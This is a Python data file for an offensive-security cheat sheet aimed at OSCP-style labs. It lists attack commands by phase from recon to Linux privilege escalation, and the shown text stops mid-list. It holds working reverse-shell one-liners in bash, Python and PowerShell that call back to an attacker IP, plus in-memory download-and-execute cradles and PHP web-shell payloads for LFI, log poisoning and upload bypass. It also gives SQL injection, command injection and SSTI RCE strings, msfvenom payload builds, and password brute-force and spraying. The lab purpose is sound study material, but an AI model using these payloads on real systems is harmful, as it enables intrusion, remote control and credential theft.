# -*- coding: utf-8 -*-
"""
Command Arsenal - single source of truth for every technique.
Both the searchable HTML page and the Markdown reference are generated from
this file by build.py, so they can never drift.

Schema per technique:
  phase  : kill-chain phase (must be one of PHASES)
  title  : short human name
  tags   : keywords you'd search for (nmap, smb, privesc, ...)
  cmd    : the command(s), verbatim; $IP = target, 10.10.14.x / $LHOST = you
  decode : list of (fragment, meaning) - the piece-by-piece breakdown
  why    : why/when you reach for it, and the gotcha it solves
"""

PHASES = [
    "Recon",
    "Enumeration",
    "Web Exploitation",
    "Finding & Modifying Exploits",
    "Access & Shells",
    "File Transfers",
    "Password Attacks",
    "Linux Privesc",
    "Windows Privesc",
    "Active Directory",
    "Pivoting & Tunneling",
]


def t(phase, title, tags, cmd, decode=None, why="", gotcha=""):
    return {
        "phase": phase,
        "title": title,
        "tags": tags,
        "cmd": cmd.strip("\n"),
        "decode": decode or [],
        "why": why,
        "gotcha": gotcha,
    }


TECHNIQUES = []

# ---------------------------------------------------------------------------
# RECON
# ---------------------------------------------------------------------------
TECHNIQUES += [
    t("Recon", "Ping sweep a subnet", ["host-discovery", "nmap", "ping", "sweep", "subnet"],
      "nmap -sn 10.10.10.0/24 -oA nmap/hosts",
      [("-sn", "no port scan - host discovery only (ICMP + ARP + a couple of probes)"),
       ("10.10.10.0/24", "the whole /24, i.e. .0 to .255"),
       ("-oA", "save normal/greppable/XML output under one basename")],
      "First move on a lab network or an AD range: find which hosts are alive before you scan ports. On a local segment ARP makes this reliable even when ICMP is filtered."),

    t("Recon", "ARP scan on the local segment", ["host-discovery", "arp", "netdiscover", "layer2"],
      "sudo netdiscover -r 10.10.10.0/24",
      [("-r", "range to scan"),
       ("sudo", "raw ARP needs root")],
      "ARP can't be firewalled on your own broadcast domain, so this finds hosts that drop ICMP. Only works when you're layer-2 adjacent (same VLAN / VPN segment)."),

    t("Recon", "fping fast liveness check", ["host-discovery", "fping", "sweep", "scriptable"],
      "fping -asgq 10.10.10.0/24",
      [("-a", "show only alive hosts"), ("-s", "print stats at the end"),
       ("-g", "generate the target list from the range"), ("-q", "quiet - no per-probe noise")],
      "Pipe the alive list straight into a scan loop. Lighter than nmap when you only need 'who's up'."),
]

# ---------------------------------------------------------------------------
# ENUMERATION
# ---------------------------------------------------------------------------
TECHNIQUES += [
    t("Enumeration", "Two-stage Nmap (the hero scan)", ["nmap", "port-scan", "tcp", "recon", "enumeration"],
      "nmap -p- --min-rate 10000 -oA nmap/alltcp $IP\n"
      "nmap -p 22,80,443 -sCV -oA nmap/scripts $IP",
      [("-p-", "all 65535 TCP ports"),
       ("--min-rate 10000", ">=10k packets/sec so the full sweep finishes in ~30s, not 20 min"),
       ("-sC", "run the default NSE script set"),
       ("-sV", "version-detect each open service (-sCV = both)"),
       ("-oA", "save all three output formats")],
      "Running scripts against 65k ports is slow and loud. Find the open ports fast, then go deep on only those. This single pattern opens almost every box."),

    t("Enumeration", "UDP top-ports scan", ["nmap", "udp", "snmp", "tftp", "port-scan"],
      "sudo nmap -sU --top-ports 100 -oA nmap/udp $IP",
      [("-sU", "UDP scan (needs root for raw sockets)"),
       ("--top-ports 100", "the 100 most common UDP ports - a full -sU is painfully slow")],
      "Services like SNMP (161), TFTP (69), IKE (500) and DNS live on UDP and never show in a TCP scan. SNMP in particular hands out a goldmine with the right community string."),

    t("Enumeration", "Nmap vuln / safe NSE scripts", ["nmap", "nse", "vuln", "scripts"],
      "nmap -sV --script vuln -oA nmap/vuln $IP",
      [("--script vuln", "run every NSE script in the 'vuln' category"),
       ("-sV", "versions first so the scripts know what to test")],
      "A quick CVE sanity check (e.g. ms17-010, shellshock, heartbleed). Treat hits as leads to verify by hand - NSE gives false positives and OSCP won't accept 'nmap said so'."),

    t("Enumeration", "Pin the hostname in /etc/hosts", ["hosts", "vhost", "dns", "web", "etc-hosts"],
      'echo "10.10.10.10 box.htb www.box.htb" | sudo tee -a /etc/hosts',
      [("tee -a", "append the line to /etc/hosts (needs sudo)"),
       ("box.htb www.box.htb", "every name the app uses - add them all")],
      "Half of web boxes redirect or 403 until you reach them by name instead of IP (name-based virtual hosting). The moment you see a redirect to a hostname, add it here."),

    t("Enumeration", "Directory brute-force with feroxbuster", ["feroxbuster", "web", "content-discovery", "fuzzing", "dirbusting"],
      "feroxbuster -u http://$IP -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt -x php,txt,html",
      [("-u", "base URL"),
       ("-w", "wordlist"),
       ("-x php,txt,html", "append each extension to every word"),
       ("(default)", "feroxbuster recurses automatically into every directory it finds")],
      "Recursion is the point: it finds /admin, then immediately fuzzes inside /admin. Catch-all first tool for hidden paths, backups and panels."),

    t("Enumeration", "Directory brute-force with gobuster / ffuf", ["gobuster", "ffuf", "web", "content-discovery", "fuzzing"],
      "gobuster dir -u http://$IP -w /usr/share/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt -x php,txt\n"
      "ffuf -u http://$IP/FUZZ -w /usr/share/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt -e .php,.txt",
      [("FUZZ", "ffuf's injection marker - replaced by each word"),
       ("-x / -e", "extensions to append"),
       ("-u", "target URL")],
      "Same job, different tools - have a backup when one chokes on a weird server. ffuf is faster and its filters (-fc, -fs, -mc) are better for noisy apps."),

    t("Enumeration", "Virtual-host (vhost) fuzzing", ["ffuf", "vhost", "subdomain", "web", "host-header", "fuzzing"],
      'ffuf -u http://$IP -H "Host: FUZZ.box.htb" -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -fs 1234',
      [('-H "Host: FUZZ.box.htb"', "fuzz the Host header - same IP, different sites"),
       ("-fs 1234", "filter out the default-response size so only real vhosts show"),
       ("-w", "subdomain wordlist")],
      "One IP can serve many apps keyed on the Host header. First run it, note the baseline response size, then set -fs to that size to hide the noise. Add every hit to /etc/hosts.",
      "If -fs hides everything, the baseline varies per request - switch to filtering by word count (-fw) or line count (-fl) instead."),

    t("Enumeration", "Parameter fuzzing", ["ffuf", "parameter", "web", "fuzzing", "lfi", "idor"],
      "ffuf -u 'http://$IP/index.php?FUZZ=key' -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt -fs 0",
      [("?FUZZ=key", "fuzz the parameter name"),
       ("-fs 0", "hide empty responses"),
       ("burp-parameter-names.txt", "common GET/POST param names")],
      "Finds hidden parameters that unlock LFI, IDOR or debug behaviour (?file=, ?debug=, ?admin=). The app often behaves differently the instant a known param appears."),

    t("Enumeration", "Fingerprint the web stack", ["whatweb", "nikto", "web", "fingerprint", "recon"],
      "whatweb http://$IP\n"
      "nikto -h http://$IP",
      [("whatweb", "identify CMS, framework, server, versions, headers"),
       ("nikto -h", "scan for known-bad files, outdated software, misconfigs")],
      "Thirty seconds that often names the CMS and version, which goes straight into searchsploit. nikto is noisy but surfaces /backup, default files and dangerous methods."),

    t("Enumeration", "WordPress enumeration", ["wpscan", "wordpress", "web", "cms", "enumeration"],
      "wpscan --url http://$IP -e ap,at,u --plugins-detection aggressive",
      [("-e ap", "enumerate all plugins"), ("-e at", "all themes"), ("-e u", "users"),
       ("--plugins-detection aggressive", "probe plugin paths directly, not just the homepage")],
      "Vulnerable plugins are the usual way into WordPress. Enumerated usernames feed a password attack on /wp-login.php."),

    t("Enumeration", "SMB share listing", ["smb", "smbclient", "smbmap", "shares", "enumeration", "windows"],
      "smbclient -L //$IP/ -N\n"
      "smbmap -H $IP -u guest\n"
      "nxc smb $IP -u '' -p '' --shares",
      [("-L", "list shares"), ("-N", "no password (null session)"),
       ("-u '' -p ''", "null/anonymous creds"),
       ("--shares / smbmap", "also show your READ/WRITE access per share")],
      "Null and guest sessions still read shares on a huge number of boxes. smbmap/nxc tell you where you can WRITE, which is often the foothold (drop a payload, poison a share)."),

    t("Enumeration", "Connect to and loot an SMB share", ["smb", "smbclient", "download", "loot", "mget"],
      "smbclient //$IP/share -N\n"
      "smb> prompt off\n"
      "smb> recurse on\n"
      "smb> mget *",
      [("prompt off", "don't ask y/n for every file"),
       ("recurse on", "walk subdirectories"),
       ("mget *", "download everything")],
      "Grab the whole share in one go, then grep offline for passwords, configs, scripts and keys. Config files on open shares are a classic credential source."),

    t("Enumeration", "RID-cycle users over RPC", ["rpcclient", "rpc", "users", "enumeration", "windows", "smb"],
      'rpcclient -U "" -N $IP\n'
      "rpcclient $> enumdomusers\n"
      "rpcclient $> querydispinfo",
      [('-U "" -N', "null session, no password"),
       ("enumdomusers", "list domain/local users (and their RIDs)"),
       ("querydispinfo", "user descriptions - sometimes hold passwords")],
      "A null RPC session often dumps the full user list, which becomes your spray list. Always read the description fields - admins leave 'default pw is ...' there."),

    t("Enumeration", "enum4linux-ng one-shot", ["enum4linux", "smb", "windows", "enumeration", "rpc"],
      "enum4linux-ng -A $IP",
      [("-A", "do everything - users, groups, shares, policy, OS, RID cycling")],
      "The fire-and-forget SMB/RPC enumerator. Run it while you look elsewhere; come back to a full picture of users, shares and password policy."),

    t("Enumeration", "NFS exports", ["nfs", "showmount", "mount", "enumeration", "linux"],
      "showmount -e $IP\n"
      "sudo mount -t nfs $IP:/export /mnt/nfs -o nolock",
      [("showmount -e", "list exported NFS shares"),
       ("mount -t nfs", "mount the export locally"),
       ("-o nolock", "skip the lock manager (avoids hangs)")],
      "Open exports are read/write loot. If root_squash is off you can plant a SUID binary as root here - see the Linux Privesc entry for the full chain."),

    t("Enumeration", "SNMP walk", ["snmp", "snmpwalk", "udp", "enumeration", "community-string"],
      "snmpwalk -v2c -c public $IP\n"
      "snmpwalk -v2c -c public $IP 1.3.6.1.4.1.77.1.2.25",
      [("-v2c", "SNMP version 2c"),
       ("-c public", "the community string (default 'public'/'private')"),
       ("1.3.6.1.4.1.77.1.2.25", "the OID for the Windows user list")],
      "SNMP leaks processes (with command-line passwords), listening ports, software and user accounts. Brute the community string with onesixtyone if 'public' fails."),

    t("Enumeration", "LDAP anonymous bind", ["ldap", "ldapsearch", "enumeration", "active-directory"],
      'ldapsearch -x -H ldap://$IP -s base namingcontexts\n'
      'ldapsearch -x -H ldap://$IP -b "dc=box,dc=htb"',
      [("-x", "simple (anonymous) auth"),
       ("-H", "the LDAP URI"),
       ("-s base namingcontexts", "ask the server for its base DN first"),
       ("-b", "search base to dump")],
      "Ask the server for its naming context, then dump it. Anonymous LDAP often reveals users, groups and sometimes passwords in description fields on AD boxes."),

    t("Enumeration", "DNS zone transfer", ["dns", "dig", "axfr", "zone-transfer", "enumeration"],
      "dig axfr box.htb @$IP\n"
      "dnsrecon -d box.htb -n $IP -t axfr",
      [("axfr", "request a full zone transfer"),
       ("@$IP", "ask this specific DNS server"),
       ("-d / -n", "domain / nameserver")],
      "A misconfigured DNS server hands over every record - subdomains, internal hosts, mail servers - in one request. Instant map of the environment."),

    t("Enumeration", "Anonymous FTP", ["ftp", "anonymous", "enumeration", "download"],
      "ftp $IP      # user: anonymous  pass: anything\n"
      "wget -r ftp://anonymous:anon@$IP/",
      [("anonymous", "the default anon username"),
       ("wget -r", "recursively mirror the whole FTP tree")],
      "Anonymous FTP is common and often world-writable. Readable = source code and creds; writable + a web root = drop a web shell."),
]
# ---------------------------------------------------------------------------
# WEB EXPLOITATION
# ---------------------------------------------------------------------------
TECHNIQUES += [
    t("Web Exploitation", "Local File Inclusion (LFI)", ["lfi", "web", "path-traversal", "file-read", "php"],
      "http://$IP/index.php?page=../../../../etc/passwd\n"
      "http://$IP/index.php?page=....//....//....//etc/passwd",
      [("../", "climb one directory; stack enough to reach filesystem root"),
       ("....//", "bypass a naive one-pass strip of '../'")],
      "Read any file the web user can: /etc/passwd to enumerate users, app configs for DB creds, SSH keys. Confirm with /etc/passwd, then pivot to RCE (log poisoning / wrappers below).",
      "If the extension is appended (page=../../etc/passwd.php), try a null byte on old PHP or a path-truncation/wrapper trick."),

    t("Web Exploitation", "LFI to RCE via PHP wrappers", ["lfi", "rce", "php-filter", "php-wrapper", "web", "base64"],
      "php://filter/convert.base64-encode/resource=index.php\n"
      "data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOz8+",
      [("php://filter/convert.base64-encode", "read PHP source without executing it (leaks secrets)"),
       ("resource=", "the file to read"),
       ("data://...base64,", "smuggle a <?php system($_GET['c']);?> payload as the 'file'")],
      "Two jobs: the filter wrapper exfiltrates source code (find hardcoded creds/logic); the data wrapper turns a read into code execution when allow_url_include is on."),

    t("Web Exploitation", "LFI to RCE via log poisoning", ["lfi", "rce", "log-poisoning", "web", "php"],
      'curl http://$IP/ -A "<?php system(\\$_GET[\'c\']); ?>"\n'
      "http://$IP/index.php?page=/var/log/apache2/access.log&c=id",
      [("-A \"<?php...?>\"", "write PHP into the User-Agent, which the server logs"),
       ("page=/var/log/.../access.log", "then include the log so the PHP runs"),
       ("&c=id", "the command, read by $_GET['c']")],
      "When you can include a file but not upload one, poison a file the server writes (access log, mail, /proc/self/environ) with PHP, then include it."),

    t("Web Exploitation", "Manual UNION SQL injection", ["sqli", "sql-injection", "union", "web", "database", "manual"],
      "' ORDER BY 5-- -\n"
      "' UNION SELECT 1,2,3,4,5-- -\n"
      "' UNION SELECT 1,username,password,4,5 FROM users-- -",
      [("' ", "break out of the string context"),
       ("ORDER BY n", "find the column count - error when n is too high"),
       ("UNION SELECT", "bolt your own row onto the result set"),
       ("-- -", "comment out the rest of the original query")],
      "OSCP bans sqlmap, so do it by hand: count columns, find which ones print, then pull data from information_schema. Manual SQLi also teaches you exactly what the app is doing.",
      "Column count must match and types must be compatible - use NULLs (UNION SELECT NULL,NULL,...) if numbers error out."),

    t("Web Exploitation", "Command injection", ["command-injection", "rce", "web", "injection"],
      "127.0.0.1; id\n"
      "127.0.0.1 | id\n"
      "127.0.0.1 $(id)\n"
      "127.0.0.1 `id`",
      [(";", "command separator - run mine after theirs"),
       ("|", "pipe their output into my command"),
       ("$( ) / ` `", "command substitution - works even inside quotes")],
      "Anywhere user input hits a shell (ping tools, converters, filename handlers). Confirm with a clean command like id, then go to a reverse shell.",
      "Blind? Prove it out-of-band: `ping -c1 10.10.14.x` and watch tcpdump, or `curl 10.10.14.x/$(whoami)` on your http server."),

    t("Web Exploitation", "File upload bypass", ["file-upload", "web-shell", "rce", "web", "bypass"],
      "shell.phtml / shell.php5 / shell.pHp\n"
      "Content-Type: image/png  (keep PHP body)\n"
      "GIF89a;<?php system($_GET['c']); ?>",
      [(".phtml/.php5/.pHp", "alternate PHP extensions a blocklist may miss"),
       ("Content-Type: image/png", "fake the MIME type past a weak check"),
       ("GIF89a;", "a magic-byte prefix so content-sniffing thinks it's an image")],
      "Chain the bypasses: wrong extension check, MIME check, magic-byte check - defeat each in turn. Once uploaded, browse to it and you have RCE."),

    t("Web Exploitation", "Server-Side Template Injection (SSTI)", ["ssti", "rce", "web", "jinja2", "template"],
      "{{7*7}}        -> 49 confirms\n"
      "{{config.__class__.__init__.__globals__['os'].popen('id').read()}}",
      [("{{7*7}}", "if it renders 49, templates evaluate your input"),
       ("__globals__['os'].popen", "walk Python internals to reach os and run a command")],
      "Probe with a math expression per engine ({{7*7}}, ${7*7}, #{7*7}). A hit usually means full RCE via the language's object model."),

    t("Web Exploitation", "Default / reused credentials", ["credentials", "default-creds", "web", "login", "auth"],
      "admin:admin  admin:password  tomcat:s3cret  root:root\n"
      "(try looted creds everywhere - web, SSH, SMB, DB)",
      [("looted creds everywhere", "credential reuse across services is the #1 lateral move")],
      "Before brute-forcing, try defaults and anything you've already looted. A password found in a config file almost always unlocks a second service."),
]

# ---------------------------------------------------------------------------
# FINDING & MODIFYING EXPLOITS
# ---------------------------------------------------------------------------
TECHNIQUES += [
    t("Finding & Modifying Exploits", "Search for a public exploit", ["searchsploit", "exploit-db", "cve", "exploits"],
      'searchsploit "apache 2.4"\n'
      "searchsploit -m 50383\n"
      "searchsploit -p 50383",
      [("searchsploit <terms>", "search the offline Exploit-DB mirror"),
       ("-m <id>", "mirror (copy) the exploit into the current dir"),
       ("-p <id>", "print the full path + URL")],
      "Map the exact service version (from -sV) to a known exploit. Copy it locally with -m so you can read and edit it before running - never run exploit code blind."),

    t("Finding & Modifying Exploits", "Read before you run - edit the exploit", ["exploit", "modify", "rhost", "lhost", "shellcode"],
      "# in the script, fix these before running:\n"
      "RHOST / target IP + port\n"
      "LHOST / LPORT  (your tun0 IP)\n"
      "payload / shellcode, and any hardcoded URL or path",
      [("RHOST/LHOST", "point it at the box and at YOU"),
       ("payload", "swap in your own reverse-shell/command"),
       ("hardcoded paths", "exploit authors leave /tmp, usernames, offsets baked in")],
      "Most Exploit-DB scripts don't work out of the box. Read the whole thing, understand what it does, then set the target, your listener, and the payload. This is explicitly an OSCP skill."),

    t("Finding & Modifying Exploits", "Compile a C exploit (Linux + Windows)", ["gcc", "compile", "mingw", "exploit", "cross-compile"],
      "gcc exploit.c -o exploit\n"
      "i686-w64-mingw32-gcc exploit.c -o exploit.exe -lws2_32",
      [("gcc", "compile for Linux"),
       ("i686-w64-mingw32-gcc", "cross-compile a Windows .exe from Kali"),
       ("-lws2_32", "link the Windows sockets library (needed for network code)")],
      "Kernel and privesc exploits usually ship as C source. Compile Linux ones on a matching glibc if you can; cross-compile Windows ones with mingw so you never need a Windows box."),

    t("Finding & Modifying Exploits", "Generate payloads with msfvenom", ["msfvenom", "payload", "reverse-shell", "exe", "elf", "aspx"],
      "msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.14.x LPORT=443 -f exe -o s.exe\n"
      "msfvenom -p linux/x64/shell_reverse_tcp LHOST=10.10.14.x LPORT=443 -f elf -o s.elf\n"
      "msfvenom -p java/jsp_shell_reverse_tcp LHOST=10.10.14.x LPORT=443 -f war -o s.war",
      [("-p", "the payload (staged uses '/meterpreter', stageless '_reverse_tcp')"),
       ("LHOST/LPORT", "your listener"),
       ("-f", "output format: exe, elf, war, aspx, raw, psh"),
       ("-o", "output file")],
      "Build the right file for the target: exe/elf for native, war/aspx/jsp for app servers (Tomcat/IIS). Pair a non-meterpreter payload with a plain nc listener to stay inside OSCP's tooling limits.",
      "Add '-e'/'-b' only if bad characters are a real problem - on OSCP most shells don't need an encoder, and encoders get flagged as 'just run metasploit' thinking."),
]

# ---------------------------------------------------------------------------
# ACCESS & SHELLS
# ---------------------------------------------------------------------------
TECHNIQUES += [
    t("Access & Shells", "Reverse shell one-liners (Linux)", ["reverse-shell", "bash", "nc", "python", "shell", "revshell"],
      "bash -i >& /dev/tcp/10.10.14.x/443 0>&1\n"
      "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.14.x 443 >/tmp/f\n"
      "python3 -c 'import socket,os,pty;s=socket.socket();s.connect((\"10.10.14.x\",443));[os.dup2(s.fileno(),f) for f in(0,1,2)];pty.spawn(\"/bin/bash\")'",
      [("bash -i", "interactive bash"),
       (">& /dev/tcp/IP/PORT", "redirect all I/O to a TCP socket (bash's built-in networking)"),
       ("0>&1", "wire stdin to that same socket"),
       ("mkfifo", "named pipe - the portable version when /dev/tcp is unavailable")],
      "The bash /dev/tcp one is cleanest when bash exists. The mkfifo one works on /bin/sh. The python one lands you a PTY immediately. Keep revshells.com in mind for other languages.",
      "URL-encode the payload when sending it through a web parameter, or the &, ; and spaces will break it."),

    t("Access & Shells", "Reverse shell one-liners (Windows)", ["reverse-shell", "powershell", "windows", "shell", "revshell"],
      "powershell -nop -c \"$c=New-Object System.Net.Sockets.TCPClient('10.10.14.x',443);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$sb=([Text.Encoding]::ASCII).GetBytes($r);$s.Write($sb,0,$sb.Length);$s.Flush()}\"",
      [("-nop", "no profile - skip any startup script that might interfere"),
       ("-c", "run this command string"),
       ("TCPClient / GetStream", "open a socket back to you"),
       ("iex $d", "Invoke-Expression on whatever you type - that's the shell loop")],
      "The reliable PowerShell reverse shell. Base64-encode it (-enc) when quoting through another command is painful. Pairs with a plain nc listener.",
      "Encode with: [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($cmd)) then run powershell -enc <b64>."),

    t("Access & Shells", "Catch the shell (listeners)", ["listener", "nc", "netcat", "rlwrap", "pwncat", "handler"],
      "nc -lvnp 443\n"
      "rlwrap nc -lvnp 443\n"
      "pwncat-cs -lp 443",
      [("-l", "listen"), ("-v", "verbose"), ("-n", "no DNS"), ("-p 443", "on this port"),
       ("rlwrap", "wraps nc to give arrow keys + command history in the caught shell"),
       ("pwncat-cs", "auto-stabilises the TTY and adds up/download helpers")],
      "443/80 are the ports egress filters usually allow out. rlwrap makes a raw shell bearable; pwncat does the TTY upgrade for you."),

    t("Access & Shells", "Stabilise a dumb shell (full TTY upgrade)", ["tty", "pty", "shell-upgrade", "stty", "socat", "interactive"],
      "python3 -c 'import pty;pty.spawn(\"/bin/bash\")'\n"
      "# Ctrl+Z\n"
      "stty raw -echo; fg\n"
      "# press Enter, then:\n"
      "export TERM=xterm; stty rows 50 cols 200",
      [("pty.spawn(\"/bin/bash\")", "allocate a real pseudo-terminal so su/ssh/sudo/vi work"),
       ("Ctrl+Z", "background the shell to your own terminal"),
       ("stty raw -echo", "put YOUR terminal in raw mode - keys pass through, no double echo"),
       ("fg", "foreground the shell again"),
       ("export TERM=xterm", "so clear/less/vi can draw"),
       ("stty rows/cols", "match your window size (get yours with 'stty size')")],
      "A raw nc shell has no job control, no tab-complete, and Ctrl-C kills it. This five-step dance turns it into a proper terminal. The single most-used post-foothold technique.",
      "No python? Use: script -qc /bin/bash /dev/null  as step 1. Best of all is a full socat TTY if socat is on both ends."),

    t("Access & Shells", "socat full TTY shell", ["socat", "tty", "reverse-shell", "shell-upgrade", "stable"],
      "# listener (you):\n"
      "socat file:`tty`,raw,echo=0 tcp-listen:443\n"
      "# target:\n"
      "socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:10.10.14.x:443",
      [("file:`tty`,raw,echo=0", "bind your real terminal, raw, no echo"),
       ("exec:'bash -li'", "spawn a login-interactive bash"),
       ("pty,stderr,setsid,sigint,sane", "give it a PTY, forward stderr, new session, pass Ctrl-C, sane modes")],
      "A fully interactive shell from the start - no stty dance, Ctrl-C behaves, editors work. Needs the socat binary on the target (push the static build if it's missing).")
]

# ---------------------------------------------------------------------------
# FILE TRANSFERS
# ---------------------------------------------------------------------------
TECHNIQUES += [
    t("File Transfers", "HTTP pull (the default)", ["http", "python", "wget", "curl", "file-transfer", "download"],
      "# you:\n"
      "python3 -m http.server 80\n"
      "# target:\n"
      "wget http://10.10.14.x/linpeas.sh -O /tmp/linpeas.sh\n"
      "curl http://10.10.14.x/linpeas.sh -o /tmp/linpeas.sh",
      [("python3 -m http.server 80", "serve the current directory over HTTP"),
       ("wget -O / curl -o", "save to a chosen path (use /tmp or /dev/shm - writable + often noexec-free)")],
      "The workhorse. Host your tools once, pull whatever you need. Port 80 blends with normal traffic and is usually allowed outbound."),

    t("File Transfers", "Windows download cradles", ["windows", "powershell", "certutil", "download", "file-transfer", "iwr"],
      "certutil -urlcache -split -f http://10.10.14.x/s.exe C:\\Windows\\Temp\\s.exe\n"
      "powershell -c \"Invoke-WebRequest http://10.10.14.x/s.exe -OutFile C:\\Windows\\Temp\\s.exe\"\n"
      "powershell -c \"IEX(New-Object Net.WebClient).DownloadString('http://10.10.14.x/p.ps1')\"",
      [("certutil -urlcache -f", "abuse the cert tool as a downloader (lives on every Windows)"),
       ("Invoke-WebRequest -OutFile", "PowerShell's wget"),
       ("IEX(...DownloadString)", "download and run in memory - never touches disk")],
      "Windows has no wget, so you borrow LOLBins. The DownloadString/IEX cradle runs scripts in memory, which dodges a lot of disk-based AV.",
      "C:\\Windows\\Temp is world-writable and a safe drop. If AV eats the file, go in-memory with IEX."),

    t("File Transfers", "SMB server transfer", ["smb", "impacket", "smbserver", "windows", "file-transfer"],
      "# you:\n"
      "impacket-smbserver share $(pwd) -smb2support\n"
      "# target:\n"
      "copy \\\\10.10.14.x\\share\\s.exe .\n"
      "\\\\10.10.14.x\\share\\nc.exe -e cmd 10.10.14.x 443",
      [("impacket-smbserver share <dir>", "stand up an SMB share from a folder"),
       ("-smb2support", "speak SMB2/3 for modern Windows"),
       ("\\\\IP\\share\\tool", "run a tool straight off the share - no copy needed")],
      "When HTTP is blocked, SMB usually isn't. You can even execute binaries directly off the share. Add '-user x -password y' if the target needs authenticated SMB."),

    t("File Transfers", "No-network transfer (base64)", ["base64", "file-transfer", "offline", "copy-paste"],
      "# source:\n"
      "base64 -w0 secret.kdbx\n"
      "# destination (paste the blob):\n"
      "echo '<blob>' | base64 -d > secret.kdbx",
      [("base64 -w0", "encode to a single line - no wraps to mangle on paste"),
       ("base64 -d", "decode back to the original bytes")],
      "When there's no route for a file transfer at all, your shell is still a text channel. Encode, paste, decode. Verify with md5sum on both ends for binaries.")
]
# ---------------------------------------------------------------------------
# PASSWORD ATTACKS
# ---------------------------------------------------------------------------
TECHNIQUES += [
    t("Password Attacks", "Online brute-force with hydra", ["hydra", "brute-force", "ssh", "http-post-form", "password"],
      "hydra -l admin -P /usr/share/wordlists/rockyou.txt ssh://$IP\n"
      "hydra -L users.txt -P rockyou.txt $IP http-post-form \"/login:user=^USER^&pass=^PASS^:Invalid\"",
      [("-l / -L", "single username / username list"),
       ("-P", "password list"),
       ("http-post-form", "module: path : POST body with ^USER^/^PASS^ : failure string"),
       (":Invalid", "the text shown on a FAILED login - hydra treats its absence as success")],
      "For services (SSH, FTP, RDP) and web login forms. The whole trick on http-post-form is getting the failure string right - capture one failed login in Burp to see the exact body and error.",
      "Throttle with -t 4 on SSH or you'll trip lockouts/connection drops and get false negatives."),

    t("Password Attacks", "Identify then crack a hash", ["hashcat", "john", "hash", "cracking", "hashid"],
      "hashid '$6$abc...'   # or: name-that-hash -t '<hash>'\n"
      "hashcat -m 1800 hash.txt rockyou.txt\n"
      "john --wordlist=rockyou.txt hash.txt",
      [("hashid / name-that-hash", "identify the hash type"),
       ("-m 1800", "hashcat mode: sha512crypt (/etc/shadow)"),
       ("hashcat / john", "GPU vs CPU - john auto-detects, hashcat is faster with a mode")],
      "Know the type before you burn hours. Common modes: 0=MD5, 100=SHA1, 1000=NTLM, 1800=sha512crypt, 3200=bcrypt, 13100=Kerberoast, 18200=AS-REP, 5600=NetNTLMv2."),

    t("Password Attacks", "Extract a crackable hash from a file", ["john", "2john", "ssh2john", "zip2john", "keepass", "cracking"],
      "ssh2john id_rsa > hash.txt\n"
      "zip2john secret.zip > hash.txt\n"
      "keepass2john Database.kdbx > hash.txt\n"
      "john --wordlist=rockyou.txt hash.txt",
      [("*2john", "convert an encrypted file (SSH key, zip, KeePass, Office...) into a john hash"),
       ("john --wordlist", "then crack it")],
      "A password-protected id_rsa, zip, KeePass DB or Office doc is just an offline hash. Convert, crack, open. Looted KeePass/zip is a recurring privesc and lateral step."),

    t("Password Attacks", "Build a target-specific wordlist", ["cewl", "wordlist", "rules", "mutate", "password"],
      "cewl -d 2 -m 5 http://$IP -w words.txt\n"
      "hashcat --force words.txt -r /usr/share/hashcat/rules/best64.rule --stdout > mutated.txt",
      [("cewl -d 2 -m 5", "spider the site 2 deep, grab words >=5 chars"),
       ("-r best64.rule", "apply 64 common mutations (Password -> P@ssw0rd1 ...)"),
       ("--stdout", "print the mutations instead of cracking")],
      "When rockyou fails, the password is often on the company website. Scrape it, then mutate with rules to cover capitalisation, numbers and leet."),

    t("Password Attacks", "Spray / stuff creds across a service", ["password-spray", "nxc", "crackmapexec", "smb", "reuse"],
      "nxc smb $IP -u users.txt -p 'Winter2025!' --continue-on-success\n"
      "nxc smb $IP -u admin -p looted_pass --local-auth",
      [("-u users.txt -p <one pass>", "spray ONE password across many users (avoids lockout)"),
       ("--continue-on-success", "keep going after the first hit"),
       ("--local-auth", "authenticate against the local SAM, not the domain")],
      "Spraying (one password, many users) is safe against lockout policies; brute-forcing one user isn't. Always re-test looted creds against every host - reuse is everywhere.")
]

# ---------------------------------------------------------------------------
# LINUX PRIVESC
# ---------------------------------------------------------------------------
TECHNIQUES += [
    t("Linux Privesc", "sudo -l (always first)", ["sudo", "privesc", "gtfobins", "linux"],
      "sudo -l\n"
      "# then look the binary up on GTFOBins, e.g. sudo allows 'less':\n"
      "sudo less /etc/profile  ->  !/bin/sh",
      [("sudo -l", "what you may run as root (sometimes with NOPASSWD)"),
       ("GTFOBins", "the lookup table from 'binary I can run as root' to 'root shell'"),
       ("!/bin/sh", "less/more/vi/man can shell out while running as root")],
      "The first command on every Linux foothold. One misconfigured sudo entry is the whole box. If NOPASSWD isn't set you still need the user's password."),

    t("Linux Privesc", "Hunt SUID binaries", ["suid", "find", "privesc", "gtfobins", "linux"],
      "find / -perm -4000 -type f 2>/dev/null\n"
      "getcap -r / 2>/dev/null",
      [("-perm -4000", "the SUID bit - the binary runs as its owner (often root)"),
       ("-type f", "files only"),
       ("2>/dev/null", "hide the permission-denied noise"),
       ("getcap -r /", "also list Linux capabilities (cap_setuid on python = instant root)")],
      "Any non-standard SUID binary is a privesc lead - check it on GTFOBins. Capabilities are the modern cousin: cap_setuid+ep on perl/python/ruby gives root directly."),

    t("Linux Privesc", "Automated enum: linpeas + pspy", ["linpeas", "pspy", "privesc", "enumeration", "cron", "linux"],
      "./linpeas.sh -a | tee linpeas.out\n"
      "./pspy64",
      [("linpeas.sh -a", "run every check; red+yellow = very likely privesc"),
       ("tee", "watch it live and keep a copy to re-read"),
       ("pspy64", "watch processes + cron as a NON-root user, no setup")],
      "linpeas surfaces the obvious wins; pspy catches the subtle one - a root cron job running a script you can write to. Leave pspy running a few minutes and watch for scheduled tasks."),

